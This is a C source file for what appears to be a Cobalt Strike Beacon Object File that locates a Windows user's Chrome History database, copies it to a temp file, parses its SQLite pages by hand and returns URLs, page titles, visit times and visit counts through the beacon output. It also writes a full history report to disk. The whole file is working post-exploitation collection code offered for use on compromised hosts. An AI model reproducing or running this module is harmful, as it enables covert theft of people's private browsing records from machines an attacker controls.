#include "bofdefs.h"
#include <shlobj.h>
#include <string.h>
#include <stdint.h>
#include <stdbool.h>

extern "C" {
#include "beacon.h"

    DFR(MSVCRT, malloc);
    DFR(KERNEL32, FileTimeToSystemTime);
    DFR(MSVCRT, free);
    DFR(MSVCRT, strlen);
    DFR(MSVCRT, strcat);
    DFR(MSVCRT, strcmp);
    DFR(MSVCRT, strncmp);
    DFR(KERNEL32, CreateFileA);
    DFR(KERNEL32, WriteFile);
    DFR(KERNEL32, CloseHandle);
    DFR(MSVCRT, memcpy);
    DFR(MSVCRT, _itoa);
    DFR(MSVCRT, _stricmp);
    DFR(MSVCRT, _strdup);
  

    DFR(MSVCRT, realloc);
    DFR(KERNEL32, GetTempPathA);
    DFR(KERNEL32, CopyFileA);
    DFR(KERNEL32, DeleteFileA);
    DFR(KERNEL32, lstrcpyA);
    DFR(KERNEL32, GetTickCount);
    DFR(KERNEL32, GetFileAttributesA);
    DFR(KERNEL32, CreateFileA);
    DFR(KERNEL32, GetFileSize);
    DFR(KERNEL32, ReadFile);
    DFR(KERNEL32, CloseHandle);
    DFR(KERNEL32, GetEnvironmentVariableA);
    DFR(KERNEL32, GetLastError);
    DFR(USER32, wsprintfA);

    // 定义宏映射
#define malloc MSVCRT$malloc
#define free MSVCRT$free
#define strlen MSVCRT$strlen
#define strcat MSVCRT$strcat
#define strcmp MSVCRT$strcmp
#define strncmp MSVCRT$strncmp
#define memcpy MSVCRT$memcpy
#define _itoa MSVCRT$_itoa
#define _stricmp MSVCRT$_stricmp
#define _strdup MSVCRT$_strdup
#define realloc MSVCRT$realloc
#define GetTempPathA KERNEL32$GetTempPathA
#define CopyFileA KERNEL32$CopyFileA
#define FileTimeToSystemTime KERNEL32$FileTimeToSystemTime
#define DeleteFileA KERNEL32$DeleteFileA
#define WriteFile KERNEL32$WriteFile
#define lstrcpyA KERNEL32$lstrcpyA
#define GetTickCount KERNEL32$GetTickCount
#define GetFileAttributesA KERNEL32$GetFileAttributesA
#define CreateFileA KERNEL32$CreateFileA
#define GetFileSize KERNEL32$GetFileSize
#define ReadFile KERNEL32$ReadFile
#define CloseHandle KERNEL32$CloseHandle
#define GetEnvironmentVariableA KERNEL32$GetEnvironmentVariableA
#define GetLastError KERNEL32$GetLastError
#define wsprintfA USER32$wsprintfA



// Global variables
    char g_history_path[MAX_PATH];
    char g_temp_path[MAX_PATH];

    // SQLite 相关结构
    typedef struct {
        long long row_id;
        char* item_type;
        char* item_name;
        char* table_name;
        long long root_num;
        char* sql_statement;
    } sqlite_master_entry_t;

    typedef struct {
        long long row_id;
        char** content;
        int content_count;
    } table_entry_t;

    typedef struct {
        long long size;
        long long type;
    } record_header_field_t;

    typedef struct {
        uint8_t* db_bytes;
        size_t db_size;
        uint16_t page_size;
        uint64_t encoding;
        sqlite_master_entry_t* master_table_entries;
        int master_count;
        table_entry_t* table_entries;
        int table_count;
        char** field_names;
        int field_count;
    } sqlite_handler_t;

    // SQLite data type sizes
    static const uint8_t SQLDataTypeSize[] = { 0, 1, 2, 3, 4, 6, 8, 8, 0, 0 };

    // 函数声明
    int read_table_from_offset(sqlite_handler_t* handler, uint64_t offset);
    void read_master_table(sqlite_handler_t* handler, uint64_t offset);
    char* my_strtok(char* str, const char* delim);
    char* my_strchr(const char* str, int ch);
    void long_long_to_string(long long value, char* buffer, int buffer_size);
    int sqlite_get_row_count(sqlite_handler_t* handler);
    char* sqlite_get_value(sqlite_handler_t* handler, int row_num, int field);
    void convert_chrome_timestamp(const char* timestamp_str, char* output, int max_len);

    // 简单的整数转字符串函数
    void int_to_string(int value, char* buffer, int buffer_size) {
        _itoa(value, buffer, 10);
    }


    void long_long_to_string(long long value, char* buffer, int buffer_size) {
        if (value == 0) {
            buffer[0] = '0';
            buffer[1] = '\0';
            return;
        }

        char temp[32];
        int index = 0;
        int is_negative = 0;

        if (value < 0) {
            is_negative = 1;
            value = -value;
        }

        // 转换为字符串（反向）
        while (value > 0 && index < 31) {
            temp[index] = '0' + (value % 10);
            value /= 10;
            index++;
        }

        int buffer_index = 0;

        // 添加负号
        if (is_negative && buffer_index < buffer_size - 1) {
            buffer[buffer_index++] = '-';
        }

        // 反转字符串
        for (int i = index - 1; i >= 0 && buffer_index < buffer_size - 1; i--) {
            buffer[buffer_index++] = temp[i];
        }

        buffer[buffer_index] = '\0';
    }

    char* my_strchr(const char* str, int ch) {
        while (*str) {
            if (*str == ch) {
                return (char*)str;
            }
            str++;
        }
        return NULL;
    }

    long long my_atoll(const char* str) {
        if (!str || strlen(str) == 0) {
            return 0;
        }

        long long result = 0;
        int sign = 1;
        int i = 0;

        // 跳过空白字符
        while (str[i] == ' ' || str[i] == '\t' || str[i] == '\n' || str[i] == '\r') {
            i++;
        }

        // 检查符号
        if (str[i] == '-') {
            sign = -1;
            i++;
        }
        else if (str[i] == '+') {
            i++;
        }

        // 转换数字
        while (str[i] >= '0' && str[i] <= '9') {
            result = result * 10 + (str[i] - '0');
            i++;
        }

        return result * sign;
    }

    // 全局变量替代静态变量
    char* g_strtok_last = NULL;

    // 自定义 strtok 函数（不使用静态变量）
    char* my_strtok(char* str, const char* delim) {
        if (str) g_strtok_last = str;
        if (!g_strtok_last) return NULL;

        // 跳过分隔符
        while (*g_strtok_last && my_strchr(delim, *g_strtok_last)) {
            g_strtok_last++;
        }
        if (!*g_strtok_last) return NULL;

        char* start = g_strtok_last;
        while (*g_strtok_last && !my_strchr(delim, *g_strtok_last)) {
            g_strtok_last++;
        }
        if (*g_strtok_last) {
            *g_strtok_last = '\0';
            g_strtok_last++;
        }
        else {
            g_strtok_last = NULL;
        }
        return start;
    }


    void strcat_safe(char* dest, const char* src, int max_len) {
        int dest_len = strlen(dest);
        int src_len = strlen(src);

        if (dest_len + src_len < max_len - 1) {
            strcat(dest, src);
        }
    }

    void write_history_to_file(sqlite_handler_t* handler, const char* filename) {
        HANDLE hFile = CreateFileA(filename, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hFile == INVALID_HANDLE_VALUE) {
            BeaconPrintf(CALLBACK_OUTPUT, "Error: Cannot create output file\n");
            return;
        }

        int row_count = sqlite_get_row_count(handler);
        char buffer[2048];
        DWORD bytesWritten;

        // 写入文件头
        wsprintfA(buffer, "Chrome History Report\n");
        wsprintfA(buffer + strlen(buffer), "Total URLs: %d\n\n", row_count);
        WriteFile(hFile, buffer, strlen(buffer), &bytesWritten, NULL);

        // 写入每条记录
        for (int i = 0; i < row_count; i++) {
            char* url = sqlite_get_value(handler, i, 1);
            char* title = sqlite_get_value(handler, i, 2);
            char* visit_count = sqlite_get_value(handler, i, 3);
            char* last_visit_time_str = sqlite_get_value(handler, i, 5);

            char formatted_time[64];
            convert_chrome_timestamp(last_visit_time_str, formatted_time, sizeof(formatted_time));


            wsprintfA(buffer, "[%d] %s\n", i + 1, url ? url : "NULL");
            wsprintfA(buffer + strlen(buffer), "     Title: %s\n", title ? title : "NULL");
            wsprintfA(buffer + strlen(buffer), "     Last Visit: %s\n", formatted_time);
            wsprintfA(buffer + strlen(buffer), "     Visit Count: %s\n", visit_count ? visit_count : "0");
            wsprintfA(buffer + strlen(buffer), "\n");

            WriteFile(hFile, buffer, strlen(buffer), &bytesWritten, NULL);
        }

        CloseHandle(hFile);
        BeaconPrintf(CALLBACK_OUTPUT, "Results written to: %s\n", filename);
    }


    // 创建临时文件副本
    char* create_temp_copy(const char* source_path) {
        if (!source_path) {
            BeaconPrintf(CALLBACK_OUTPUT, "Error: source_path is NULL\n");
            return NULL;
        }

        char temp_dir[MAX_PATH];
        DWORD temp_path_len = GetTempPathA(MAX_PATH, temp_dir);
        if (temp_path_len == 0 || temp_path_len >= MAX_PATH) {
            BeaconPrintf(CALLBACK_OUTPUT, "Error: Cannot get temp directory\n");
            return NULL;
        }

        // 构建临时文件路径
        char temp_filename[64] = "chrome_history_";
        char tick_str[16];
        DWORD tick = GetTickCount();
        int_to_string(tick, tick_str, sizeof(tick_str));
        strcat_safe(temp_filename, tick_str, sizeof(temp_filename));
        strcat_safe(temp_filename, ".tmp", sizeof(temp_filename));

        // 检查路径长度
        if (temp_path_len + strlen(temp_filename) >= MAX_PATH) {
            BeaconPrintf(CALLBACK_OUTPUT, "Error: Path too long\n");
            return NULL;
        }

        // 构建完整路径
        lstrcpyA(g_temp_path, temp_dir);
        lstrcpyA(g_temp_path + temp_path_len, temp_filename);





        // 复制文件
        if (!CopyFileA(source_path, g_temp_path, FALSE)) {
            DWORD error = GetLastError();
            BeaconPrintf(CALLBACK_OUTPUT, "Error: CopyFileA failed\n");
            return NULL;
        }


        return g_temp_path;
    }

    void convert_chrome_timestamp(const char* timestamp_str, char* output, int max_len) {
        if (!timestamp_str || strlen(timestamp_str) == 0) {
            lstrcpyA(output, "Never");
            return;
        }

        long long timestamp = my_atoll(timestamp_str);
        if (timestamp == 0) {
            lstrcpyA(output, "Never");
            return;
        }

        // Chrome时间戳是WebKit时间戳（从1601年1月1日开始，单位是微秒）
        // 转换为Windows FILETIME（从1601年1月1日开始，单位是100纳秒）
        // 1微秒 = 10 * 100纳秒
        long long filetime = timestamp * 10;

        // 转换为SYSTEMTIME
        FILETIME ft;
        SYSTEMTIME st;

        ft.dwLowDateTime = (DWORD)(filetime & 0xFFFFFFFF);
        ft.dwHighDateTime = (DWORD)((filetime >> 32) & 0xFFFFFFFF);

        if (FileTimeToSystemTime(&ft, &st)) {
            wsprintfA(output, "%04d-%02d-%02d %02d:%02d:%02d",
                st.wYear, st.wMonth, st.wDay,
                st.wHour, st.wMinute, st.wSecond);
        }
        else {
            lstrcpyA(output, "Invalid");
        }
    }


    void cleanup_temp_file() {
        if (strlen(g_temp_path) > 0) {
            if (DeleteFileA(g_temp_path)) {
                
            }
            else {
                BeaconPrintf(CALLBACK_OUTPUT, "Warning: Failed to delete temp file\n");
            }
        }
    }

    // 检查文件是否存在
    bool file_exists(const char* path) {
        DWORD attrib = GetFileAttributesA(path);
        return (attrib != INVALID_FILE_ATTRIBUTES && !(attrib & FILE_ATTRIBUTE_DIRECTORY));
    }

    // 获取文件大小
    DWORD get_file_size(const char* path) {
        HANDLE hFile = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hFile == INVALID_HANDLE_VALUE) {
            return 0;
        }

        DWORD fileSize = GetFileSize(hFile, NULL);
        CloseHandle(hFile);
        return fileSize;
    }

    // 简单的文件信息输出
    void print_file_info(const char* path) {
        if (!file_exists(path)) {
            BeaconPrintf(CALLBACK_OUTPUT, "File does not exist\n");
            return;
        }

        DWORD size = get_file_size(path);
        BeaconPrintf(CALLBACK_OUTPUT, "File found: %s\n", path);
        BeaconPrintf(CALLBACK_OUTPUT, "File size: %d bytes\n", size);
    }

    // 转换字节为整数
    uint64_t convert_to_integer(const uint8_t* data, int start_index, int size) {
        if (size > 8 || size == 0) {
            return 0;
        }

        uint64_t result = 0;
        for (int i = 0; i < size; i++) {
            result = (result << 8) | data[start_index + i];
        }
        return result;
    }

    // 转换可变长度整数 (CVL) - 移除浮点运算
    int64_t cvl(const uint8_t* data, int start_index, int end_index) {
        end_index++;
        uint8_t buffer[8] = { 0 };
        int num4 = end_index - start_index;
        bool flag = false;

        if (num4 == 0 || num4 > 9) {
            return 0;
        }

        if (num4 == 1) {
            buffer[0] = (uint8_t)(data[start_index] & 0x7f);
            return *(int64_t*)buffer;
        }

        if (num4 == 9) {
            flag = true;
        }

        int num2 = 1;
        int num3 = 7;
        int index = 0;

        if (flag) {
            buffer[0] = data[end_index - 1];
            end_index--;
            index = 1;
        }

        int num7 = start_index;
        for (int i = end_index - 1; i >= num7; i--) {
            if (i - 1 >= start_index) {
                buffer[index] = (uint8_t)((data[i] >> (num2 - 1 & 7)) & (0xff >> num2) | (data[i - 1] << (num3 & 7)));
                num2++;
                index++;
                num3--;
            }
            else if (!flag) {
                buffer[index] = (uint8_t)((data[i] >> (num2 - 1 & 7)) & (0xff >> num2));
            }
        }

        return *(int64_t*)buffer;
    }

    // 获取可变长度 (GVL)
    int gvl(const uint8_t* data, int start_index) {
        if (start_index > 262144) {
            return 0;
        }

        int num3 = start_index + 8;
        for (int i = start_index; i <= num3; i++) {
            if (i > 262144 - 1) {
                return 0;
            }

            if ((data[i] & 0x80) != 0x80) {
                return i;
            }
        }

        return start_index + 8;
    }

    // 检查数字是否为奇数
    bool is_odd(int64_t value) {
        return (value & 1L) == 1L;
    }

    // 提取字符串
    char* extract_string(const uint8_t* data, int offset, int length, uint64_t encoding) {
        if (offset + length > 262144) {
            return NULL;
        }

        char* result = (char*)malloc(length + 1);
        if (!result) return NULL;

        memcpy(result, data + offset, length);
        result[length] = '\0';

        return result;
    }

    // 读取主表
    void read_master_table(sqlite_handler_t* handler, uint64_t offset) {
        if (offset >= handler->db_size) return;

        if (handler->db_bytes[offset] == 13) {
            // Leaf page
            uint16_t num2 = (uint16_t)(convert_to_integer(handler->db_bytes, offset + 3, 2) - 1);

            if (handler->master_table_entries) {
                handler->master_table_entries = (sqlite_master_entry_t*)realloc(
                    handler->master_table_entries,
                    sizeof(sqlite_master_entry_t) * (handler->master_count + num2 + 1)
                );
            }
            else {
                handler->master_table_entries = (sqlite_master_entry_t*)malloc(
                    sizeof(sqlite_master_entry_t) * (num2 + 1)
                );
            }

            int length = handler->master_count;
            handler->master_count += num2 + 1;

            for (int i = 0; i <= num2; i++) {
                uint64_t num = convert_to_integer(handler->db_bytes, offset + 8 + i * 2, 2);
                if (offset != 100) {
                    num += offset;
                }

                int end_index = gvl(handler->db_bytes, num);
                int64_t num7 = cvl(handler->db_bytes, num, end_index);
                int num6 = gvl(handler->db_bytes, num + (end_index - num) + 1);

                handler->master_table_entries[length + i].row_id = cvl(
                    handler->db_bytes,
                    num + (end_index - num) + 1,
                    num6
                );

                num = num + (num6 - num) + 1;
                end_index = gvl(handler->db_bytes, num);
                num6 = end_index;
                int64_t num5 = cvl(handler->db_bytes, num, end_index);

                int64_t numArray[5];
                int index = 0;
                do {
                    end_index = num6 + 1;
                    num6 = gvl(handler->db_bytes, end_index);
                    numArray[index] = cvl(handler->db_bytes, end_index, num6);

                    if (numArray[index] > 9) {
                        if (is_odd(numArray[index])) {
                            // 移除浮点运算，使用整数运算
                            numArray[index] = (numArray[index] - 13) / 2;
                        }
                        else {
                            numArray[index] = (numArray[index] - 12) / 2;
                        }
                    }
                    else {
                        numArray[index] = SQLDataTypeSize[numArray[index]];
                    }
                    index++;
                } while (index <= 4);

                // Extract strings based on encoding
                int str_offset = num + num5;

                handler->master_table_entries[length + i].item_type = extract_string(
                    handler->db_bytes, str_offset, (int)numArray[0], handler->encoding
                );

                str_offset += numArray[0];
                handler->master_table_entries[length + i].item_name = extract_string(
                    handler->db_bytes, str_offset, (int)numArray[1], handler->encoding
                );

                str_offset += numArray[1] + numArray[2];
                handler->master_table_entries[length + i].root_num = convert_to_integer(
                    handler->db_bytes, str_offset, (int)numArray[3]
                );

                str_offset += numArray[3];
                handler->master_table_entries[length + i].sql_statement = extract_string(
                    handler->db_bytes, str_offset, (int)numArray[4], handler->encoding
                );

                handler->master_table_entries[length + i].table_name = NULL;
            }
        }
        else if (handler->db_bytes[offset] == 5) {
            // Internal page
            uint16_t num11 = (uint16_t)(convert_to_integer(handler->db_bytes, offset + 3, 2) - 1);

            for (int j = 0; j <= num11; j++) {
                uint16_t start_index = (uint16_t)convert_to_integer(handler->db_bytes, offset + 12 + j * 2, 2);
                uint64_t new_offset = (offset == 100)
                    ? (convert_to_integer(handler->db_bytes, start_index, 4) - 1) * handler->page_size
                    : (convert_to_integer(handler->db_bytes, offset + start_index, 4) - 1) * handler->page_size;
                read_master_table(handler, new_offset);
            }

            uint64_t rightmost_offset = (convert_to_integer(handler->db_bytes, offset + 8, 4) - 1) * handler->page_size;
            read_master_table(handler, rightmost_offset);
        }
    }

    // 读取表
    int sqlite_read_table(sqlite_handler_t* handler, const char* table_name) {
        int index = -1;
        for (int i = 0; i < handler->master_count; i++) {
            if (_stricmp(handler->master_table_entries[i].item_name, table_name) == 0) {
                index = i;
                break;
            }
        }

        if (index == -1) {
            return 0;
        }

        // Parse field names from SQL statement
        char* sql = handler->master_table_entries[index].sql_statement;
        char* paren_pos = my_strchr(sql, '(');
        
        if (!paren_pos) return 0;

        char* sql_copy = _strdup(paren_pos + 1);
        char* token = my_strtok(sql_copy, ",");
        handler->field_count = 0;
        handler->field_names = NULL;

        while (token) {
            // Trim whitespace
            while (*token == ' ') token++;

            // Find space to get field name
            char* space_pos = my_strchr(token, ' ');
            if (space_pos) {
                *space_pos = '\0';
            }

            if (strncmp(token, "UNIQUE", 6) == 0) {
                break;
            }

            handler->field_names = (char**)realloc(handler->field_names, sizeof(char*) * (handler->field_count + 1));
            handler->field_names[handler->field_count] = _strdup(token);
            handler->field_count++;

            token = my_strtok(NULL, ",");
        }

        free(sql_copy);

        return read_table_from_offset(handler, (handler->master_table_entries[index].root_num - 1) * handler->page_size);
    }


    int read_table_from_offset(sqlite_handler_t* handler, uint64_t offset) {
        if (offset >= handler->db_size) return false;

        if (handler->db_bytes[offset] == 13) {
            // Leaf page
            int num2 = (int)(convert_to_integer(handler->db_bytes, offset + 3, 2) - 1);

            if (handler->table_entries) {
                handler->table_entries = (table_entry_t*)realloc(
                    handler->table_entries,
                    sizeof(table_entry_t) * (handler->table_count + num2 + 1)
                );
            }
            else {
                handler->table_entries = (table_entry_t*)malloc(sizeof(table_entry_t) * (num2 + 1));
            }

            int length = handler->table_count;
            handler->table_count += num2 + 1;

            for (int i = 0; i <= num2; i++) {
                record_header_field_t* field_array = (record_header_field_t*)malloc(sizeof(record_header_field_t));
                int field_count = 0;

                uint64_t num = convert_to_integer(handler->db_bytes, offset + 8 + i * 2, 2);
                if (offset != 100) {
                    num += offset;
                }

                int end_index = gvl(handler->db_bytes, num);
                int64_t num9 = cvl(handler->db_bytes, num, end_index);
                int num8 = gvl(handler->db_bytes, num + (end_index - num) + 1);

                handler->table_entries[length + i].row_id = cvl(
                    handler->db_bytes,
                    num + (end_index - num) + 1,
                    num8
                );

                num = num + (num8 - num) + 1;
                end_index = gvl(handler->db_bytes, num);
                num8 = end_index;
                int64_t num7 = cvl(handler->db_bytes, num, end_index);
                int64_t num10 = num - end_index + 1;

                int j = 0;
                while (num10 < num7) {
                    field_array = (record_header_field_t*)realloc(field_array, sizeof(record_header_field_t) * (j + 1));

                    end_index = num8 + 1;
                    num8 = gvl(handler->db_bytes, end_index);
                    field_array[j].type = cvl(handler->db_bytes, end_index, num8);

                    if (field_array[j].type > 9) {
                        if (is_odd(field_array[j].type)) {
                            field_array[j].size = (field_array[j].type - 13) / 2;
                        }
                        else {
                            field_array[j].size = (field_array[j].type - 12) / 2;
                        }
                    }
                    else {
                        field_array[j].size = SQLDataTypeSize[field_array[j].type];
                    }

                    num10 = num10 + (num8 - end_index) + 1;
                    j++;
                }

                field_count = j;
                handler->table_entries[length + i].content = (char**)malloc(sizeof(char*) * field_count);
                handler->table_entries[length + i].content_count = field_count;

                int num4 = 0;
                for (int k = 0; k < field_count; k++) {
                    if (field_array[k].type > 9) {
                        if (!is_odd(field_array[k].type)) {
                            if (handler->encoding == 1) {
                                handler->table_entries[length + i].content[k] = extract_string(
                                    handler->db_bytes,
                                    num + num7 + num4,
                                    (int)field_array[k].size,
                                    handler->encoding
                                );
                            }
                            else {
                                handler->table_entries[length + i].content[k] = extract_string(
                                    handler->db_bytes,
                                    num + num7 + num4,
                                    (int)field_array[k].size,
                                    handler->encoding
                                );
                            }
                        }
                        else {
                            handler->table_entries[length + i].content[k] = extract_string(
                                handler->db_bytes,
                                num + num7 + num4,
                                (int)field_array[k].size,
                                handler->encoding
                            );
                        }
                    }
                    else {
                        // 修复：正确处理整数类型，特别是8字节整数
                        if (field_array[k].size == 8) {
                            // 8字节整数，直接读取
                            int64_t int_value = convert_to_integer(
                                handler->db_bytes,
                                num + num7 + num4,
                                (int)field_array[k].size
                            );
                            handler->table_entries[length + i].content[k] = (char*)malloc(32);
                            // 使用自定义的长整型转字符串函数
                            long_long_to_string(int_value, handler->table_entries[length + i].content[k], 32);
                        }
                        else if (field_array[k].size == 4) {
                            // 4字节整数
                            int32_t int_value = (int32_t)convert_to_integer(
                                handler->db_bytes,
                                num + num7 + num4,
                                (int)field_array[k].size
                            );
                            handler->table_entries[length + i].content[k] = (char*)malloc(32);
                            int_to_string(int_value, handler->table_entries[length + i].content[k], 32);
                        }
                        else if (field_array[k].size == 2) {
                            // 2字节整数
                            int16_t int_value = (int16_t)convert_to_integer(
                                handler->db_bytes,
                                num + num7 + num4,
                                (int)field_array[k].size
                            );
                            handler->table_entries[length + i].content[k] = (char*)malloc(32);
                            int_to_string(int_value, handler->table_entries[length + i].content[k], 32);
                        }
                        else if (field_array[k].size == 1) {
                            // 1字节整数
                            int8_t int_value = (int8_t)convert_to_integer(
                                handler->db_bytes,
                                num + num7 + num4,
                                (int)field_array[k].size
                            );
                            handler->table_entries[length + i].content[k] = (char*)malloc(32);
                            int_to_string(int_value, handler->table_entries[length + i].content[k], 32);
                        }
                        else {
                            // 其他大小的整数，使用原来的方法
                            int64_t int_value = convert_to_integer(
                                handler->db_bytes,
                                num + num7 + num4,
                                (int)field_array[k].size
                            );
                            handler->table_entries[length + i].content[k] = (char*)malloc(32);
                            int_to_string((int)int_value, handler->table_entries[length + i].content[k], 32);
                        }
                    }

                    num4 += field_array[k].size;
                }

                free(field_array);
            }
        }
        else if (handler->db_bytes[offset] == 5) {
            // Internal page
            uint16_t num14 = (uint16_t)(convert_to_integer(handler->db_bytes, offset + 3, 2) - 1);

            for (int m = 0; m <= num14; m++) {
                uint16_t num13 = (uint16_t)convert_to_integer(handler->db_bytes, offset + 12 + m * 2, 2);
                uint64_t new_offset = (convert_to_integer(handler->db_bytes, offset + num13, 4) - 1) * handler->page_size;
                read_table_from_offset(handler, new_offset);
            }

            uint64_t rightmost_offset = (convert_to_integer(handler->db_bytes, offset + 8, 4) - 1) * handler->page_size;
            read_table_from_offset(handler, rightmost_offset);
        }

        return true;
    }


    sqlite_handler_t* sqlite_handler_init(const char* filename) {
        HANDLE hFile;
        DWORD fileSize;
        uint8_t* db_bytes;
        DWORD bytesRead;


        hFile = CreateFileA(filename, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hFile == INVALID_HANDLE_VALUE) {
            BeaconPrintf(CALLBACK_OUTPUT, "Error: Cannot open file\n");
            return NULL;
        }


        fileSize = GetFileSize(hFile, NULL);
        if (fileSize == INVALID_FILE_SIZE) {
            CloseHandle(hFile);
            BeaconPrintf(CALLBACK_OUTPUT, "Error: Cannot get file size\n");
            return NULL;
        }


        db_bytes = (uint8_t*)malloc(fileSize);
        if (!db_bytes) {
            CloseHandle(hFile);
            BeaconPrintf(CALLBACK_OUTPUT, "Error: Cannot allocate memory\n");
            return NULL;
        }

        if (!ReadFile(hFile, db_bytes, fileSize, &bytesRead, NULL) || bytesRead != fileSize) {
            free(db_bytes);
            CloseHandle(hFile);
            BeaconPrintf(CALLBACK_OUTPUT, "Error: Cannot read file\n");
            return NULL;
        }
        CloseHandle(hFile);


        if (strncmp((char*)db_bytes, "SQLite format 3", 15) != 0) {
            free(db_bytes);
            BeaconPrintf(CALLBACK_OUTPUT, "Error: Not a valid SQLite file\n");
            return NULL;
        }

        if (db_bytes[0x34] != 0) {
            free(db_bytes);
            BeaconPrintf(CALLBACK_OUTPUT, "Error: Auto-vacuum capable database is not supported\n");
            return NULL;
        }


        sqlite_handler_t* handler = (sqlite_handler_t*)malloc(sizeof(sqlite_handler_t));
        if (!handler) {
            free(db_bytes);
            BeaconPrintf(CALLBACK_OUTPUT, "Error: Cannot allocate handler\n");
            return NULL;
        }

        handler->db_bytes = db_bytes;
        handler->db_size = fileSize;
        handler->page_size = (uint16_t)convert_to_integer(db_bytes, 0x10, 2);
        handler->encoding = convert_to_integer(db_bytes, 0x38, 4);

        if (handler->encoding == 0) {
            handler->encoding = 1;
        }

        handler->master_table_entries = NULL;
        handler->master_count = 0;
        handler->table_entries = NULL;
        handler->table_count = 0;
        handler->field_names = NULL;
        handler->field_count = 0;

        read_master_table(handler, 100);

        BeaconPrintf(CALLBACK_OUTPUT, "SQLite file loaded successfully\n");
        BeaconPrintf(CALLBACK_OUTPUT, "Page size: %d\n", handler->page_size);
        BeaconPrintf(CALLBACK_OUTPUT, "Encoding: %d\n", handler->encoding);
        BeaconPrintf(CALLBACK_OUTPUT, "Master entries: %d\n", handler->master_count);

        return handler;
    }


    void sqlite_handler_cleanup(sqlite_handler_t* handler) {
        if (!handler) return;

        if (handler->db_bytes) {
            free(handler->db_bytes);
        }


        if (handler->master_table_entries) {
            for (int i = 0; i < handler->master_count; i++) {
                free(handler->master_table_entries[i].item_type);
                free(handler->master_table_entries[i].item_name);
                free(handler->master_table_entries[i].sql_statement);
            }
            free(handler->master_table_entries);
        }


        if (handler->table_entries) {
            for (int i = 0; i < handler->table_count; i++) {
                for (int j = 0; j < handler->table_entries[i].content_count; j++) {
                    free(handler->table_entries[i].content[j]);
                }
                free(handler->table_entries[i].content);
            }
            free(handler->table_entries);
        }
        if (handler->field_names) {
            for (int i = 0; i < handler->field_count; i++) {
                free(handler->field_names[i]);
            }
            free(handler->field_names);
        }

        free(handler);
    }

    int sqlite_get_row_count(sqlite_handler_t* handler) {
        return handler->table_count;
    }

    char* sqlite_get_value(sqlite_handler_t* handler, int row_num, int field) {
        if (row_num >= handler->table_count) {
            return NULL;
        }

        if (field >= handler->table_entries[row_num].content_count) {
            return NULL;
        }

        return handler->table_entries[row_num].content[field];
    }


    int extract_chrome_history(sqlite_handler_t* handler) {
        BeaconPrintf(CALLBACK_OUTPUT, "Starting Chrome history extraction\n");

        if (!sqlite_read_table(handler, "urls")) {
            BeaconPrintf(CALLBACK_OUTPUT, "Error: Failed to read urls table\n");
            return 0;
        }

        int row_count = sqlite_get_row_count(handler);
        BeaconPrintf(CALLBACK_OUTPUT, "Found %d URLs\n", row_count);

        // 创建输出文件
        char output_file[MAX_PATH];
        lstrcpyA(output_file, g_temp_path);
        // 将 .tmp 替换为 .txt
        char* ext = my_strchr(output_file, '.');
        if (ext) {
            lstrcpyA(ext, ".txt");
        }

        // 显示基本信息
        BeaconPrintf(CALLBACK_OUTPUT, "=== Chrome History URLs ===\n");
        int count = 0;
        for (int i = 0; i < row_count && i < 50; i++) {
            char* id = sqlite_get_value(handler, i, 0);
            char* url = sqlite_get_value(handler, i, 1);
            char* title = sqlite_get_value(handler, i, 2);
            char* visit_count = sqlite_get_value(handler, i, 3);
            char* typed_count = sqlite_get_value(handler, i, 4);
            char* last_visit_time_str = sqlite_get_value(handler, i, 5);
            char* hidden = sqlite_get_value(handler, i, 6);

            // 转换时间戳
            char formatted_time[64];
            convert_chrome_timestamp(last_visit_time_str, formatted_time, sizeof(formatted_time));

            count++;
            BeaconPrintf(CALLBACK_OUTPUT, "[%d] %s\n", count, url ? url : "NULL");
            BeaconPrintf(CALLBACK_OUTPUT, "     Title: %s\n", title ? title : "NULL");
            BeaconPrintf(CALLBACK_OUTPUT, "     Last Visit: %s\n", formatted_time);
            BeaconPrintf(CALLBACK_OUTPUT, "     Visit Count: %s\n", visit_count ? visit_count : "0");
            BeaconPrintf(CALLBACK_OUTPUT, "\n");
        }

        if (row_count > 50) {
            BeaconPrintf(CALLBACK_OUTPUT, "... (%d more rows)\n", row_count - 50);
        }

        BeaconPrintf(CALLBACK_OUTPUT, "Total URLs displayed: %d\n", count);

        // 写入文件
        write_history_to_file(handler, output_file);

        BeaconPrintf(CALLBACK_OUTPUT, "Chrome history extraction completed\n");
        return 1;
    }




    // BOF entry function
    void go(char* args, int len) {
        datap parser;
        BeaconDataParse(&parser, args, len);

        char localappdata[MAX_PATH];
        DWORD env_len = GetEnvironmentVariableA("LOCALAPPDATA", localappdata, MAX_PATH);
        if (env_len == 0 || env_len >= MAX_PATH) {
            BeaconPrintf(CALLBACK_OUTPUT, "Error: Cannot get LOCALAPPDATA\n");
            return;
        }

        // 只检查一个 Chrome History 路径
        wsprintfA(g_history_path, "%s\\Google\\Chrome\\User Data\\Default\\History", localappdata);

        if (!file_exists(g_history_path)) {
            BeaconPrintf(CALLBACK_OUTPUT, "Error: Chrome History file not found\n");
            return;
        }

        BeaconPrintf(CALLBACK_OUTPUT, "Found Chrome History file\n");

        // 创建临时副本
        char* temp_path = create_temp_copy(g_history_path);
        if (!temp_path) {
            BeaconPrintf(CALLBACK_OUTPUT, "Error: Failed to create temporary copy\n");
            return;
        }

        // 初始化SQLite处理器
        sqlite_handler_t* handler = sqlite_handler_init(temp_path);
        if (!handler) {
            BeaconPrintf(CALLBACK_OUTPUT, "Error: Failed to initialize SQLite handler\n");
            cleanup_temp_file();
            return;
        }

        // 提取Chrome历史记录
        if (extract_chrome_history(handler)) {
            BeaconPrintf(CALLBACK_OUTPUT, "Chrome history extraction successful\n");
        }
        else {
            BeaconPrintf(CALLBACK_OUTPUT, "Chrome history extraction failed\n");
        }

        // 清理资源
        sqlite_handler_cleanup(handler);
        cleanup_temp_file();

        BeaconPrintf(CALLBACK_OUTPUT, "Chrome History file processing completed\n");
    }

} // extern "C" end

#ifdef _DEBUG
int main(void) {
    go(NULL, 0);
    return 0;
}
#endif
